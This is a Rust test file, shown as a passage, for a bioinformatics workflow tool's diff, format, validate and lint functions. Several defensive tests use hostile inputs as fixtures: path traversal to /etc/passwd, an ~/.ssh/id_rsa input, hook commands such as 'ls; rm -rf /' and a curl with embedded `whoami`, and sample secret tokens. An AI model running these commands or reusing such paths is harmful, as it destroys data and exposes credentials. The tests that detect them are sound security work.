        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(diffs.iter().any(|d| d.description.contains("rule added")));
    }

    #[test]
    fn diff_defaults_change_detected() {
        let toml_a = r#"
            [workflow]
            name = "test"

            [defaults]
            threads = 2

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"

            [defaults]
            threads = 4

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(
            diffs
                .iter()
                .any(|d| d.category == "defaults" && d.description.contains("threads")),
            "defaults threads change must be detected: {diffs:?}"
        );
    }

    #[test]
    fn diff_pairs_count_change_detected() {
        let toml_a = r#"
            [workflow]
            name = "test"

            [[pairs]]
            pair_id = "P1"
            experiment = "E1"
            control = "C1"

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"

            [[pairs]]
            pair_id = "P1"
            experiment = "E1"
            control = "C1"

            [[pairs]]
            pair_id = "P2"
            experiment = "E2"
            control = "C2"

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(
            diffs.iter().any(|d| d.category == "pairs"),
            "pairs count change must be detected: {diffs:?}"
        );
    }

    #[test]
    fn diff_pair_membership_swap_detected() {
        let toml_a = r#"
            [workflow]
            name = "test"

            [[pairs]]
            pair_id = "P1"
            experiment = "E1"
            control = "C1"

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"

            [[pairs]]
            pair_id = "P1"
            experiment = "C1"
            control = "E1"

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(
            diffs.iter().any(|d| d.category == "pairs"),
            "swapping experiment/control within a pair must be detected: {diffs:?}"
        );
    }

    #[test]
    fn diff_sample_group_membership_change_detected() {
        let toml_a = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1", "S2", "S3"]

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1", "S2", "S4"]

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(
            diffs.iter().any(|d| d.category == "sample_groups"),
            "replacing one sample with another (same count) must be detected: {diffs:?}"
        );
    }

    #[test]
    fn diff_removed_rule() {
        let toml_a = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            shell = "echo hello"

            [[rules]]
            name = "step2"
            shell = "echo world"
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            shell = "echo hello"
        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(diffs.iter().any(|d| d.description.contains("rule removed")));
    }

    #[test]
    fn diff_changed_field() {
        let toml_a = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hello"
            threads = 4
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hello"
            threads = 16
        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(
            diffs
                .iter()
                .any(|d| d.description.contains("threads changed"))
        );
    }

    #[test]
    fn diff_changed_script_field() {
        // The `script` field is the script-file counterpart of `shell` —
        // a change there must surface in the diff just the same (live API
        // test: swapping old.sh → new.sh reported zero diffs).
        let toml_a = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            script = "old.sh"
        "#;
        let toml_b = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            script = "new.sh"
        "#;
        let a = WorkflowConfig::parse(toml_a).unwrap();
        let b = WorkflowConfig::parse(toml_b).unwrap();
        let diffs = diff_workflows(&a, &b);
        assert!(
            diffs
                .iter()
                .any(|d| d.description.contains("script changed"))
        );
    }

    // ---- format_workflow new-fields tests -----------------------------------

    #[test]
    fn format_workflow_includes_depends_on() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "setup"
            shell = "echo setup"

            [[rules]]
            name = "step1"
            depends_on = ["setup"]
            shell = "echo step1"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("depends_on = [\"setup\"]"));
    }

    #[test]
    fn format_workflow_converges_with_check() {
        // F-1 regression: format must be idempotent under parse — formatting
        // the output of format_workflow again must not change it, otherwise
        // `format` followed by `format --check` fails forever.
        let toml = r#"
            [workflow]
            name = "pairs"
            version = "1.0.0"

            [[pairs]]
            pair_id = "CASE_001"
            experiment = "EXP_01"
            control = "CTRL_01"

            [[rules]]
            name = "step1"
            shell = "echo hi"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let once = format_workflow(&config);
        assert!(
            !once.contains("paired_pairs_list"),
            "always-injected derived key must not be emitted: {once}"
        );
        assert!(!once.contains("paired_pairs_count"));
        let reparsed = WorkflowConfig::parse(&once).unwrap();
        let twice = format_workflow(&reparsed);
        assert_eq!(once, twice, "format(parse(format(x))) != format(x)");
    }

    #[test]
    fn format_workflow_keeps_user_declared_lists() {
        // `samples_list` is NOT engine-injected-only: users may declare entries
        // that exist nowhere else, so the formatter must keep it verbatim.
        let toml = r#"
            [workflow]
            name = "lists"
            version = "1.0.0"

            [config]
            samples_list = "manual"

            [[rules]]
            name = "step1"
            shell = "echo hi"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(
            formatted.contains("samples_list = \"manual\""),
            "user-declared samples_list must survive formatting"
        );
    }

    #[test]
    fn format_workflow_includes_retry_delay() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            retries = 3
            retry_delay = "30s"
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("retry_delay = \"30s\""));
        assert!(formatted.contains("retries = 3"));
    }

    #[test]
    fn format_workflow_includes_on_success() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            on_success = "echo done"
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("on_success = \"echo done\""));
    }

    #[test]
    fn lint_warns_unlocked_environment() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"
            description = "test"
            author = "author"

            [[rules]]
            name = "align"
            description = "desc"
            shell = "echo hi"
            output = ["out.txt"]
            log = "log.txt"

            [rules.environment]
            conda = "envs/align.yaml"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w016 = diagnostics.iter().find(|d| d.code == "W016");
        assert!(w016.is_some(), "should warn about unlocked conda env");
        assert!(w016.unwrap().message.contains("lockfile"));
    }

    #[test]
    fn format_workflow_includes_on_failure() {
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "step1"
            on_failure = "notify admin"
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let formatted = format_workflow(&config);
        assert!(formatted.contains("on_failure = \"notify admin\""));
    }

    // ---- E009: Path traversal detection ----------------------------------------

    #[test]
    fn validate_e009_path_traversal_in_output() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["../../../etc/passwd"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E009"));
    }

    #[test]
    fn validate_e009_path_traversal_in_input() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["../../../data/secret.txt"]
            output = ["out.txt"]
            shell = "cat {input} > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E009"));
    }

    #[test]
    fn validate_e009_no_error_for_safe_paths() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["data/input.txt"]
            output = ["results/output.txt"]
            shell = "cat {input} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.errors().iter().any(|d| d.code == "E009"));
    }

    // ---- E010: Undefined env_group references -----------------------------------

    #[test]
    fn validate_e010_undefined_env_group() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"
            env_group = "undefined_group"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E010"));
    }

    #[test]
    fn validate_e010_defined_env_group_passes() {
        let toml = r#"
            [workflow]
            name = "test"

            [env_groups.qc]
            conda = "envs/qc.yaml"

            [[rules]]
            name = "step1"
            input = ["in.txt"]
            output = ["out.txt"]
            shell = "cat {input} > {output}"
            env_group = "qc"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.errors().iter().any(|d| d.code == "E010"));
    }

    // ---- W017: Absolute path warning -------------------------------------------

    #[test]
    fn validate_w017_absolute_path_in_output() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["/etc/output.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.diagnostics.iter().any(|d| d.code == "W017"));
    }

    #[test]
    fn validate_w017_absolute_path_in_input() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["/data/reference.fa"]
            output = ["out.txt"]
            shell = "cat {input} > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.diagnostics.iter().any(|d| d.code == "W017"));
    }

    #[test]
    fn validate_w017_no_warning_for_relative_paths() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["data/input.txt"]
            output = ["results/output.txt"]
            shell = "cat {input} > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.diagnostics.iter().any(|d| d.code == "W017"));
    }

    // ---- W018: Home directory warning ------------------------------------------

    #[test]
    fn validate_w018_home_directory_in_output() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["~/output.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.diagnostics.iter().any(|d| d.code == "W018"));
    }

    #[test]
    fn validate_w018_home_directory_in_input() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["~/.ssh/id_rsa"]
            output = ["out.txt"]
            shell = "cat {input} > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.diagnostics.iter().any(|d| d.code == "W018"));
    }

    #[test]
    fn validate_w018_no_warning_for_relative_paths() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["data/input.txt"]
            output = ["results/output.txt"]
            shell = "cat {input} > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.diagnostics.iter().any(|d| d.code == "W018"));
    }

    // ---- Secret scanning patterns ----------------------------------------------

    #[test]
    fn secret_scanning_detects_stripe_key() {
        let diags = scan_for_secrets("api_key = sk-test123456789");
        assert!(diags.iter().any(|d| d.message.contains("Stripe")));
    }

    #[test]
    fn secret_scanning_detects_github_token() {
        let diags = scan_for_secrets("token = ghp_1234567890abcdef");
        assert!(diags.iter().any(|d| d.message.contains("GitHub")));
    }

    #[test]
    fn secret_scanning_detects_gitlab_token() {
        let diags = scan_for_secrets("token = glpat-1234567890abcdef");
        assert!(diags.iter().any(|d| d.message.contains("GitLab")));
    }

    #[test]
    fn secret_scanning_detects_password_pattern() {
        let diags = scan_for_secrets("password = my_secret_password");
        assert!(diags.iter().any(|d| d.message.contains("password")));
    }

    #[test]
    fn secret_scanning_detects_api_key_pattern() {
        let diags = scan_for_secrets("api_key = AKIAIOSFODNN7EXAMPLE");
        assert!(diags.iter().any(|d| d.message.contains("API key")));
    }

    // ---- W020-W022: Hook command safety -----------------------------------------

    #[test]
    fn lint_w020_pre_exec_dangerous_pattern() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            pre_exec = "echo $(whoami)"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W020"));
    }

    #[test]
    fn lint_w020_pre_exec_safe_no_warning() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            pre_exec = "mkdir -p output"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W021"));
    }

    #[test]
    fn lint_w021_on_success_dangerous_pattern() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            on_success = "ls; rm -rf /"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W021"));
    }

    #[test]
    fn lint_w021_on_success_safe_no_warning() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            on_success = "echo completed"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W021"));
    }

    #[test]
    fn lint_w022_on_failure_dangerous_pattern() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            retries = 1
            on_failure = "curl http://x.com`whoami`"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W022"));
    }

    #[test]
    fn lint_w022_on_failure_safe_no_warning() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            retries = 1
            on_failure = "notify admin"
            output = ["out.txt"]
            shell = "process data"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W022"));
    }

    #[test]
    fn lint_executes_without_declared_outputs() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "produce"
            shell = "echo data > sra/x.fastq"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics.iter().any(|d| d.code == "W019"),
            "a rule executing a command with no declared outputs must warn: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w021_script_content_referencing_output_without_edge() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("scripts")).unwrap();
        std::fs::write(
            dir.path().join("scripts/merge.py"),
            "for f in 00_fastq/*.fastq.gz:\n    merge(f)\n",
        )
        .unwrap();
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "dump"
            output = ["00_fastq/{sample}.fastq.gz"]
            shell = "echo hi > 00_fastq/x.fastq.gz"

            [[rules]]
            name = "merge"
            script = "scripts/merge.py"
            output = ["merged.fastq.gz"]
        "#;
        let config: WorkflowConfig = toml::from_str(toml).unwrap();
        let diagnostics = lint_format(&config, Some(dir.path()));
        assert!(
            diagnostics
                .iter()
                .any(|d| d.code == "W021" && d.rule.as_deref() == Some("merge")),
            "script content referencing dump's output dir must warn: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w021_when_ordering_edge_exists() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("scripts")).unwrap();
        std::fs::write(
            dir.path().join("scripts/merge.py"),
            "for f in 00_fastq/*.fastq.gz:\n    merge(f)\n",
        )
        .unwrap();
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "dump"
            output = ["00_fastq/{sample}.fastq.gz"]
            shell = "echo hi > 00_fastq/x.fastq.gz"

            [[rules]]
            name = "merge"
            depends_on = ["dump"]
            script = "scripts/merge.py"
            output = ["merged.fastq.gz"]
        "#;
        let config: WorkflowConfig = toml::from_str(toml).unwrap();
        let diagnostics = lint_format(&config, Some(dir.path()));
        assert!(
            !diagnostics.iter().any(|d| d.code == "W021"),
            "an existing depends_on edge must silence W020: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w021_script_edge_reported_once_regardless_of_rule_count() {
        // Regression: the script-edge scan used to run once per rule inside
        // the per-rule loop, so an N-rule workflow emitted the same W021
        // diagnostic N times (live-checked: 3 rules → 3 copies).
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("scripts")).unwrap();
        std::fs::write(
            dir.path().join("scripts/merge.py"),
            "for f in 00_fastq/*.fastq.gz:\n    merge(f)\n",
        )
        .unwrap();
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[rules]]
            name = "dump"
            output = ["00_fastq/{sample}.fastq.gz"]
            shell = "echo hi > 00_fastq/x.fastq.gz"

            [[rules]]
            name = "unrelated"
            output = ["other/{sample}.txt"]
            shell = "echo other"

            [[rules]]
            name = "merge"
            script = "scripts/merge.py"
            output = ["merged.fastq.gz"]
        "#;
        let config: WorkflowConfig = toml::from_str(toml).unwrap();
        let diagnostics = lint_format(&config, Some(dir.path()));
        let script_edge_hits = diagnostics
            .iter()
            .filter(|d| d.code == "W021" && d.rule.as_deref() == Some("merge"))
            .count();
        assert_eq!(
            script_edge_hits, 1,
            "the same script-edge violation must be reported exactly once: {diagnostics:?}"
        );
    }

    #[test]
    fn validate_flags_config_routed_cycle() {
        // Issue #466: a cycle routed through `{config.*}` templates was
        // invisible to E006 — the empty-config DAG build could not infer
        // the edges, so validate passed a workflow that deadlocks at run
        // time (run.rs builds the SAME dag with config values).
        let cycle = r#"
            [workflow]
            name = "test"

            [config]
            out = "res"

            [[rules]]
            name = "a"
            input = ["res/b.txt"]
            output = ["res/a.txt"]
            shell = "cp res/b.txt res/a.txt"

            [[rules]]
            name = "b"
            input = ["res/a.txt"]
            output = ["res/b.txt"]
            shell = "cp res/a.txt res/b.txt"
        "#;
        let config = WorkflowConfig::parse(cycle).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().any(|d| d.code == "E006"),
            "a config-routed cycle must be detected: {result:?}"
        );

        // Same shape, acyclic — no E006 (no false positives from the new
        // config-routed edges).
        let chain = cycle
            .replace("input = [\"res/b.txt\"]", "input = [\"raw.txt\"]")
            .replace("cp res/b.txt res/a.txt", "cp raw.txt res/a.txt");
        let config = WorkflowConfig::parse(&chain).unwrap();
        let result = validate_format(&config);
        assert!(
            !result.diagnostics.iter().any(|d| d.code == "E006"),
            "an acyclic config-routed chain must stay clean: {result:?}"
        );
    }

    #[test]
    fn validate_flags_self_dependency() {
        // The DAG builder drops self-edges on purpose (directory write-back
        // patterns), so an explicit `depends_on = ["itself"]` must be caught
        // directly instead of silently disappearing into E006.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "a"
            shell = "echo a"
            depends_on = ["a"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result
                .diagnostics
                .iter()
                .any(|d| d.code == "E006" && d.message.contains("depends on itself")),
            "a self-dependency must be flagged: {result:?}"
        );
    }

    #[test]
    fn lint_config_routed_consumer_suppresses_leaf_flag() {
        // Issue #466: a producer whose only consumer reaches it through a
        // config-routed input used to look like a leaf — W007 suggested
        // marking it `target = true` even though it feeds downstream work.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            out = "res"

            [[rules]]
            name = "produce"
            output = ["{config.out}/a.txt"]
            shell = "echo data > {config.out}/a.txt"

            [[rules]]
            name = "consume"
            input = ["res/a.txt"]
            output = ["res/final.txt"]
            shell = "cat res/a.txt > {config.out}/final.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics
                .iter()
                .any(|d| d.code == "W007" && d.rule.as_deref() == Some("produce")),
            "a config-routed consumer must make the producer a non-leaf: {diagnostics:?}"
        );
    }

    #[test]
    fn validate_gated_off_rule_skips_existence_check() {
        // Issue #493 (sarek regression): a rule whose `when` evaluates
        // false under the current config can never run — its (absolute)
        // inputs must NOT hard-fail validate. Gate on -> the check applies.
        let dir = tempfile::tempdir().unwrap();
        let toml = |enabled: &str| {
            format!(
                r#"
[workflow]
name = "test"

[config]
prepare_reference = {0}
reference = "{1}/missing/ref.fa"

[[rules]]
name = "bwa_index"
input = ["{{config.reference}}"]
output = ["{{config.reference}}.bwt"]
when = "config.prepare_reference"
shell = "bwa index {{config.reference}}"
"#,
                enabled,
                dir.path().display()
            )
        };
        let config = WorkflowConfig::parse(&toml("false")).unwrap();
        let result = validate_format(&config);
        assert!(
            !result
                .diagnostics
                .iter()
                .any(|d| d.code == "E010" || d.code == "W020"),
            "a when-gated-off rule's missing inputs must be silent: {result:?}"
        );

        let config = WorkflowConfig::parse(&toml("true")).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().any(|d| d.code == "E010"),
            "the same rule, gated on, must still be existence-checked: {result:?}"
        );
    }

    #[test]
    fn validate_empty_scatter_rule_skips_existence_check() {
        // Issue #616: a scatter rule whose `values` +
        // `resolve_config_list(values_from)` resolve to zero values
        // produces zero instances — it can never run, so its inputs
        // (absolute or relative) must NOT fail validate. Empty-string
        // config values additionally rendered `{config.dir}/{config.file}`
        // to `/.txt` (absolute → E010 instead of W020).
        let dir = tempfile::tempdir().unwrap();
        let toml = |gene_set_dir: &str, background: &str, items: &str| {
            format!(
                r#"
[workflow]
name = "test"

[config]
txt_gene_set_dir = "{0}"
txt_gene_set_background = "{1}"
items = {2}

[[rules]]
name = "enrich"
input = ["{{config.txt_gene_set_dir}}/{{config.txt_gene_set_background}}.txt"]
output = ["enrich/{{item}}.tsv"]
shell = "Rscript enrich.R"

[rules.scatter]
variable = "item"
values_from = "config.items"
"#,
                gene_set_dir, background, items
            )
        };
        // Declared empty `values` also fan out to zero instances.
        let empty_values = r#"
[workflow]
name = "test"

[[rules]]
name = "enrich"
input = ["missing/input.txt"]
output = ["enrich/{item}.tsv"]
shell = "Rscript enrich.R"

[rules.scatter]
variable = "item"
values = []
"#;

        // 1. Empty config list (both values empty strings → the
        //    `{config.*}/{config.*}.txt` template renders to `/.txt`,
        //    the issue's exact repro; `items = []` makes
        //    `resolve_config_list` yield zero values) — must be silent.
        let config = WorkflowConfig::parse(&toml("", "", "[]")).unwrap();
        let result = validate_format(&config);
        assert!(
            !result
                .diagnostics
                .iter()
                .any(|d| d.code == "E010" || d.code == "W020"),
            "an empty-scatter rule's missing inputs must be silent: {result:?}"
        );

        // 2. Non-empty config list → the input becomes a real
        //    per-value path and the check must fire (W020 for
        //    relative paths, E010 for absolute — tempdir is absolute).
        //    `items` resolves, so the scatter is NOT empty and the
        //    exemption must not swallow the check.
        let real_dir = dir.path().join("gene_sets");
        std::fs::create_dir(&real_dir).unwrap();
        let config = WorkflowConfig::parse(&toml(
            real_dir.to_str().unwrap(),
            "h.all.v2023.1.HGNC.symbols.gmt",
            r#"["h.all.v2023.1.HGNC.symbols"]"#,
        ))
        .unwrap();
        let result = validate_format(&config);
        assert!(
            result
                .diagnostics
                .iter()
                .any(|d| d.code == "W020" || d.code == "E010"),
            "the same rule with resolvable non-empty values must still be \
             existence-checked: {result:?}"
        );

        // 3. Declared empty `values` array → zero instances → silent.
        let config = WorkflowConfig::parse(empty_values).unwrap();
        let result = validate_format(&config);
        assert!(
            !result
                .diagnostics
                .iter()
                .any(|d| d.code == "E010" || d.code == "W020"),
            "a values = [] scatter rule must skip the existence check: {result:?}"
        );

        // 4. UNRESOLVABLE `values_from` (missing config key) → NOT
        //    empty: the executor expands zero instances silently, so
        //    the check MUST stay active — a typo in `values_from` must
        //    surface instead of silently passing validate.
        let toml_unresolved = r#"
[workflow]
name = "test"

[[rules]]
name = "enrich"
input = ["/nonexistent/absolute/ref.txt"]
output = ["enrich/{item}.tsv"]
shell = "Rscript enrich.R"

[rules.scatter]
variable = "item"
values_from = "config.typo_key"
"#;
        let config = WorkflowConfig::parse(toml_unresolved).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().any(|d| d.code == "E010"),
            "an unresolvable values_from must keep the rule existence-checked: {result:?}"
        );
    }

    #[test]
    fn validate_config_routed_producer_satisfies_concrete_input() {
        // Issue #467: the producer writes `{config.out}/x.txt`; the
        // concrete consumer input used to be flagged missing because
        // generated_by_upstream compared RAW strings. The input does not
        // exist on disk — the producer declaration must cover it.
        let dir = tempfile::tempdir().unwrap();
        let toml = format!(
            r#"
[workflow]
name = "test"

[config]
out = "{}"

[[rules]]
name = "produce"
output = ["{{config.out}}/x.txt"]
shell = "echo data > {{config.out}}/x.txt"

[[rules]]
name = "consume"
input = ["{}/x.txt"]
output = ["{{config.out}}/final.txt"]
shell = "cat res/x.txt > {{config.out}}/final.txt"
"#,
            dir.path().display(),
            dir.path().display()
        );
        let config = WorkflowConfig::parse(&toml).unwrap();
        let result = validate_format(&config);
        assert!(
            !result
                .diagnostics
                .iter()
                .any(|d| d.code == "W020" || d.code == "E010"),
            "a concrete input produced under a config-routed template must not be \
             flagged missing: {result:?}"
        );
    }

    #[test]
    fn validate_checks_existence_of_config_routed_input() {
        // Issue #467: a pure `{config.reference}` input was never
        // existence-checked (`is_concrete` keyed on the RAW template).
        // Existing file → silent; nonexistent absolute path → E010.
        let dir = tempfile::tempdir().unwrap();
        let real = dir.path().join("ref.fa");
        std::fs::write(&real, b"ACGT").unwrap();
        let toml = |path: &str| {
            format!(
                r#"
[workflow]
name = "test"

[config]
reference = "{path}"

[[rules]]
name = "index"
input = ["{{config.reference}}"]
output = ["index/ref.fa.fai"]
shell = "samtools faidx {{config.reference}}"
"#
            )
        };
        let config = WorkflowConfig::parse(&toml(real.to_str().unwrap())).unwrap();
        let result = validate_format(&config);
        assert!(
            !result
                .diagnostics
                .iter()
                .any(|d| d.code == "W020" || d.code == "E010"),
            "an existing config-routed input must pass silently: {result:?}"
        );

        let missing = toml(&format!("{}/nope.fa", dir.path().display()));
        let config = WorkflowConfig::parse(&missing).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().any(|d| d.code == "E010"),
            "a nonexistent config-routed ABSOLUTE input must be E010: {result:?}"
        );
    }

    #[test]
    fn lint_no_w019_for_declared_outputs() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "produce"
            output = ["x.fastq"]
            shell = "echo data > x.fastq"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(!diagnostics.iter().any(|d| d.code == "W019"));
    }

    #[test]
    fn lint_no_w019_for_rule_with_dependents() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "produce"
            shell = "echo data > sra/x.fastq"

            [[rules]]
            name = "consume"
            input = ["sra/x.fastq"]
            output = ["out.txt"]
            shell = "cat sra/x.fastq > out.txt"
            depends_on = ["produce"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W019"),
            "an output-less rule with dependents already orders against them via \
             depends_on — W019's suggestion could never silence the warning: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w019_when_condition_is_false() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "never_runs"
            when = "false"
            shell = "echo data > sra/x.fastq"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W019"),
            "a rule with when = \"false\" can never execute — missing outputs are moot: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_no_w019_when_gate_evaluates_false() {
        // #739: the gate verdict comes from the evaluator, not just the
        // literal "false" string — a config-false gate keeps W019 silent
        // for the same reason.
        let toml = r#"
            [workflow]
